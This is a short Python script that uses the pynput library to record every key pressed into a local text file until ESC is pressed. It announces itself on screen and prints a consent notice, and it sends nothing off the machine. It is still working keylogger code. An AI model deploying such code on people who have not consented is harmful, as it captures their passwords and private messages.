from pynput import keyboard

# File where keystrokes will be saved
log_file = "keystrokes.txt"

def on_press(key):
    try:
        with open(log_file, "a") as file:
            file.write(f"{key.char}")
    except AttributeError:
        # Special keys (ENTER, SPACE, etc.)
        with open(log_file, "a") as file:
            file.write(f" [{key}] ")

def on_release(key):
    # Stop the logger when ESC is pressed
    if key == keyboard.Key.esc:
        print("\nLogging stopped.")
        return False

print("Key logging started... (Press ESC to stop)")
print("NOTE: This program logs keys ONLY with user consent.\n")

# Start listening
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()